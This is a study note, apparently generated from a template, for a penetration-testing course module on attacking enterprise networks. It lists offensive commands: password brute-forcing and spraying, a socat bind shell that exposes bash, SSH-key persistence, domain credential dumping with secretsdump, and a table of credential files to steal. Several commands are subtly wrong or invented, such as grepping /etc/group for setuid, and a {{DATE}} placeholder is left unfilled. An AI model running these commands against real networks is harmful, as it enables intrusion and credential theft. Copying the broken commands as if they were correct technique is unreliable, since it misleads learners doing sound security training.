---
tags:
  - cpts
  - penetration-testing
  - "Attacking Enterprise Networks"
date: "{{DATE}}"
status: complete
difficulty: advanced

---

# Attacking Enterprise Networks

> **🎯 Objective:** Master the full attack chain from external reconnaissance to Domain Administrator access and protected network compromise in a real-world enterprise environment.

---

## 📋 Overview

**Attacking Enterprise Networks** covers a comprehensive methodology for conducting penetration tests on enterprise networks, including external reconnaissance, web application testing, initial access, internal reconnaissance, lateral movement, Active Directory compromise, and post-exploitation activities. This module provides practical HTB Academy lab solutions to reinforce learning.

**Key Concepts:**
- External Reconnaissance
- Web Application Testing
- Initial Access & Persistence
- Internal Information Gathering
- Exploitation & Privilege Escalation
- Lateral Movement
- Active Directory Compromise

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -O --script=default <target>
dig +noall +answer +additional +authority <domain>
```

### Service-Specific Enumeration
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://<target>:21
crackmapexec smb <target> -u users.txt -p passwords.txt --shares
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| FTP anonymous access | Unauthorized file access | High |
| Weak SSH authentication | Remote code execution | Critical |
| Unrestricted file upload | Arbitrary code execution | High |
| SQL injection vulnerabilities | Data exfiltration and manipulation | Critical |
| Cross-Site Scripting (XSS) | Session hijacking, defacement | Medium |

### Misconfiguration Checklist
- [ ] FTP anonymous access enabled
- [ ] Weak SSH authentication mechanisms
- [ ] Unrestricted file upload endpoints
- [ ] SQL injection vulnerabilities in web applications
- [ ] XSS vulnerabilities in user interfaces

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Web Application Testing
```bash
eyewitness --web <target>
sqlmap -u "http://<target>/vulnerable.php?id=1"
gobuster dir -w /usr/share/wordlists/dirb/common.txt -u http://<target>/
```

### Attack Vector 2: Initial Access & Persistence
```bash
socat TCP4-LISTEN:<local_port>,fork,reuseaddr EXEC:/bin/bash
ssh-keygen -t rsa -f ~/.ssh/id_rsa
scp ~/.ssh/id_rsa.pub <user>@<target>:~/.ssh/authorized_keys
```

### Attack Vector 3: Active Directory Compromise
```bash
bloodhound --config-file /path/to/config.yml
crackmapexec smb <target> -u users.txt -p passwords.txt --kerberoast
secretsdump.py dc01.local/Administrator:<password>@<target>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
find / -name '*suid*' 2>/dev/null
grep "setuid" /etc/group
```

### Persistence & Lateral Movement
```bash
ssh-keygen -t rsa -f ~/.ssh/id_rsa
scp ~/.ssh/id_rsa.pub <user>@<target>:~/.ssh/authorized_keys
crackmapexec smb <target> -u users.txt -p passwords.txt --shares
```

---

## 🗺️ Exam Mental Model

```text
Attacking Enterprise Networks
├── External Reconnaissance
│   ├── DNS zone transfers
│   └── Web application discovery
├── Service Enumeration & Exploitation
│   ├── FTP anonymous access testing
│   └── SMTP user enumeration
├── Web Application Testing
│   ├── EyeWitness automation
│   └── SQL injection with sqlmap
├── Initial Access & Persistence
│   ├── Reverse shell establishment
│   └── SSH key extraction
├── Internal Information Gathering
│   ├── Host discovery
│   └── NFS exploitation
├── Lateral Movement
│   ├── BloodHound enumeration
│   └── Kerberoasting attacks
└── Active Directory Compromise
    ├── GenericWrite abuse
    └── DCSync privilege escalation
```

> [!SUCCESS] Attacking Enterprise Networks Rule of Thumb
> Always document each phase and its findings to build a comprehensive attack path.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| FTP anonymous access | Intrusion detection systems (IDS) | Disable anonymous access |
| Weak SSH authentication | Account lockout policies | Implement strong password policies |
| Unrestricted file upload | Web application firewalls (WAF) | Restrict file uploads to trusted directories |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Conduct thorough external reconnaissance before moving to internal testing.
> 2. Use automated tools like EyeWitness and SQLMap for web application testing.
> 3. Establish persistence through SSH key injection after gaining initial access.

---

## 🔗 Related Topics

- [[Web Application Security Testing]]
- [[Windows/Linux Privilege Escalation]]
- [[Active Directory Enumeration & Attacks]]

---

## 🧪 Practice

- [ ] HTB Room: Attacking Enterprise Networks
- [ ] CTF Challenge: Web Application Exploitation
- [ ] Reproduce exploit manually without tools